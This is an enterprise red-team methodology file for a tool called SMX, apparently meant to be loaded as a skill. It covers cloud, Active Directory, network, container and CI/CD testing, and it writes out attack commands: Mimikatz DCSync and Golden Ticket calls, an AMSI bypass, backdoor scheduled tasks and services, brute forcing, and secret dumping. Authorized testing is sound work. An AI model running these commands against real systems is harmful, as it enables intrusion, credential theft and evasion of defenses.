# SMX Enterprise & Red Team Capabilities

## Overview
Enterprise security assessment and red team engagement capabilities for SMX. Extends web app pentesting to comprehensive enterprise security testing.

## Activation Rules
- Load for enterprise assessments, internal pentests, red team engagements
- Use when scope includes cloud infrastructure, Active Directory, network devices
- Combine with 00-tech-stack-first for hybrid assessments
- Requires proper authorization and ROE documentation

## Enterprise Testing Methodology

### Phase 1: Discovery & Reconnaissance
```
# Cloud discovery
python3 tools/cloud_scanner.py --auto-detect

# Network discovery
nmap -sS -sV -O -p- <target_network>

# AD reconnaissance
bloodhound-python -d <domain> -u <user> -p <password> -c All
```

### Phase 2: Initial Access
- External service enumeration (VPN, mail, web apps)
- Credential attacks (password spraying, credential stuffing)
- Phishing simulation (cloned login pages, credential harvesting)
- Physical security testing (tailgating, social engineering)

### Phase 3: Post-Compromise
- Credential dumping (LSASS, SAM, LSA secrets)
- Lateral movement (Pass-the-Hash, Kerberoasting)
- Privilege escalation (local admin, domain admin)
- Persistence establishment (scheduled tasks, services, registry)

### Phase 4: Objective Completion
- Data exfiltration simulation
- Critical asset compromise
- Business impact demonstration
- Defense evasion testing

## Cloud Security Modules

### AWS Attack Chain
```bash
# IAM enumeration
aws iam list-users
aws iam list-roles
aws iam list-policies

# S3 bucket discovery
aws s3api list-buckets
aws s3 ls s3://bucket-name --recursive

# EC2 instance enumeration
aws ec2 describe-instances

# Lambda function discovery
aws lambda list-functions
```

### Azure Attack Chain
```bash
# Resource enumeration
az resource list
az vm list
az storage account list

# Azure AD reconnaissance
az ad user list
az ad group list
az ad app list

# Key Vault access
az keyvault list
az keyvault secret list --vault-name <vault>
```

### GCP Attack Chain
```bash
# Project discovery
gcloud projects list
gcloud compute instances list
gcloud storage buckets list

# IAM policy review
gcloud projects get-iam-policy <project-id>

# Service account enumeration
gcloud iam service-accounts list
```

## Active Directory Security

### Reconnaissance
```powershell
# PowerView commands
Get-NetDomain
Get-NetUser
Get-NetGroup
Get-NetComputer
Get-NetGPO

# BloodHound data collection
Invoke-BloodHound -CollectionMethod All
```

### Exploitation
```powershell
# Kerberoasting
Invoke-Kerberoast -OutputFormat Hashcat

# AS-REP Roasting
Get-ASREPHash -UserName <user> -Domain <domain>

# DCSync attack
Invoke-Mimikatz -Command '"lsadump::dcsync /domain:<domain> /user:<user>"'

# Golden Ticket
Invoke-Mimikatz -Command '"kerberos::golden /user:Administrator /domain:<domain> /sid:<sid> /krbtgt:<hash> /id:500 /groups:512 /ptt"'
```

### Persistence
```powershell
# Security descriptor modification
Add-DomainObjectAcl -TargetIdentity "DC=domain,DC=com" -PrincipalIdentity <user> -Rights DCSync

# Scheduled task
schtasks /create /tn "Backdoor" /tr "powershell -ep bypass -c <payload>" /sc daily /st 00:00

# Service installation
New-Service -Name "UpdateService" -BinaryPathName "C:\Windows\System32\cmd.exe /c <payload>"
```

## Network Security Testing

### VPN Appliance Testing
```bash
# Version fingerprinting
nmap -sV -p 443 <vpn_gateway>

# CVE checking
searchsploit "Citrix ADC"
searchsploit "Palo Alto GlobalProtect"
searchsploit "Fortinet FortiGate"

# Default credential testing
hydra -L users.txt -P passwords.txt <vpn_gateway> https-form-post "/vpns/index.html:login:username:password"
```

### Network Device Testing
```bash
# SNMP enumeration
snmpwalk -c public -v1 <target> 1.3.6.1.2.1.1

# TFTP configuration theft
tftp <target> get startup-config

# TACACS+/RADIUS testing
nmap -sU -p 49,1812,1813 <target>
```

## Container & CI/CD Security

### Kubernetes Testing
```bash
# API server access
kubectl get pods --all-namespaces
kubectl get secrets --all-namespaces
kubectl get serviceaccounts --all-namespaces

# Pod escape testing
kubectl exec -it <pod> -- /bin/sh
# Check for host mount, privileged mode, host network

# etcd access
etcdctl --endpoints=<etcd_ip>:2379 get / --prefix
```

### CI/CD Pipeline Testing
```bash
# Jenkins testing
curl -u <user>:<password> http://jenkins/script
# Groovy script execution for RCE

# GitHub Actions
# Check for pull_request_target misuse
# Check for self-hosted runner security

# GitLab CI
# Check for runner token exposure
# Check for artifact leakage
```

## Defense Evasion

### Windows Defense Evasion
```powershell
# AMSI bypass
[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)

# ETW bypass
[System.Diagnostics.Eventing.EventProvider].GetField('m_enabled','NonPublic,Instance').SetValue([System.Diagnostics.Eventing.EventProvider]::new('Microsoft-Windows-PowerShell'),0)

# Process hollowing
# Use CreateProcess with SUSPENDED flag, unmaps original, writes shellcode
```

### Linux Defense Evasion
```bash
# LD_PRELOAD hijacking
export LD_PRELOAD=/tmp/evil.so

# Process hiding
# Compile libprocesshider and load via LD_PRELOAD

# Root filekit
# Replace system binaries (ps, netstat, ls, find)
```

## Reporting & Deliverables

### Enterprise Report Structure
```
1. EXECUTIVE SUMMARY
   - Engagement overview
   - Key findings
   - Risk assessment
   - Immediate actions

2. TECHNICAL FINDINGS
   - Each finding with: Title, Severity, Description, Impact, Proof, Remediation
   - MITRE ATT&CK mapping
   - Affected assets

3. ATTACK CHAIN ANALYSIS
   - How findings chain together
   - Potential attack paths
   - Business impact scenarios

4. DETAILED METHODOLOGY
   - Testing approach
   - Tools used
   - Scope boundaries

5. REMEDIATION ROADMAP
   - Priority matrix
   - Technical steps
   - Timeline estimates

6. APPENDICES
   - Raw data (sanitized)
   - Tool output
   - References
```

### MITRE ATT&CK Integration
Map all findings to MITRE ATT&CK framework:
- Initial Access (TA0001)
- Execution (TA0002)
- Persistence (TA0003)
- Privilege Escalation (TA0004)
- Defense Evasion (TA0005)
- Credential Access (TA0006)
- Discovery (TA0007)
- Lateral Movement (TA0008)
- Collection (TA0009)
- Exfiltration (TA0010)
- Command and Control (TA0011)

## Tools Integration

### Required Tools
```bash
# Cloud
awscli, az-cli, gcloud, scoutsuite, pacu

# AD/Windows
bloodhound, sharphound, crackmapexec, impacket, mimikatz

# Network
nmap, masscan, responder, mitm6, bettercap

# Container
kubectl, helm, trivy, kube-hunter

# Exploitation
metasploit, cobaltstrike, empire, powersploit
```

### SMX Enterprise Commands
```bash
# Cloud assessment
smx cloud scan --provider aws
smx cloud scan --provider azure
smx cloud scan --provider gcp

# AD assessment
smx ad recon --domain <domain>
smx ad exploit --technique kerberoast
smx ad persist --method golden-ticket

# Network assessment
smx network scan --target <network>
smx network vpn --target <vpn_gateway>
smx network device --target <router>

# Container assessment
smx container scan --kubeconfig <file>
smx container exploit --pod <name>
smx container persist --namespace <ns>

# CI/CD assessment
smx cicd scan --url <jenkins_url>
smx cicd exploit --type github-actions
smx cicd persist --runner <id>
```

## Authorization & Safety

### Engagement Rules
1. **Written Authorization Required**
   - Signed ROE (Rules of Engagement)
   - Scope definition
   - Contact information
   - Emergency procedures

2. **Safety Measures**
   - Avoid production impact
   - No data destruction
   - Respect privacy
   - Legal compliance

3. **Communication**
   - Daily status updates
   - Immediate issue reporting
   - Client liaison coordination

### Testing Boundaries
- **IN SCOPE**: Defined systems, networks, applications
- **OUT OF SCOPE**: Production data, third-party systems, personal devices
- **RESTRICTED**: Denial of service, destructive testing, social engineering (without consent)

## Success Metrics

### Technical Metrics
- **Coverage**: 90%+ of MITRE ATT&CK Enterprise techniques
- **Accuracy**: 95%+ finding validation rate
- **Efficiency**: 50% time reduction vs manual testing
- **Depth**: Multiple attack chain identification

### Business Metrics
- **Risk Reduction**: Quantifiable risk score improvement
- **Compliance**: Meeting regulatory requirements
- **ROI**: Cost savings vs traditional assessments
- **Client Satisfaction**: 90%+ satisfaction rate

## Training & Certification

### Required Knowledge
- Cloud security fundamentals (AWS/Azure/GCP)
- Active Directory architecture
- Network protocols and security
- Windows/Linux internals
- Container technologies
- Red team methodologies

### Recommended Certifications
- OSCP (Offensive Security Certified Professional)
- OSCE (Offensive Security Certified Expert)
- CRTE (Certified Red Team Expert)
- CCSK (Certificate of Cloud Security Knowledge)
- CCSP (Certified Cloud Security Professional)

## Continuous Improvement

### Feedback Loop
1. **Post-Engagement Review**
   - What worked well
   - What could be improved
   - New techniques discovered
   - Tool effectiveness

2. **Skill Updates**
   - Monthly: Update CVE database
   - Quarterly: Add new attack techniques
   - Annually: Major methodology review

3. **Community Contributions**
   - Share findings (sanitized)
   - Contribute to open source tools
   - Participate in security conferences

---

**Enterprise & Red Team capabilities transform SMX from a web app pentesting tool into a comprehensive security assessment platform suitable for organizations of all sizes.**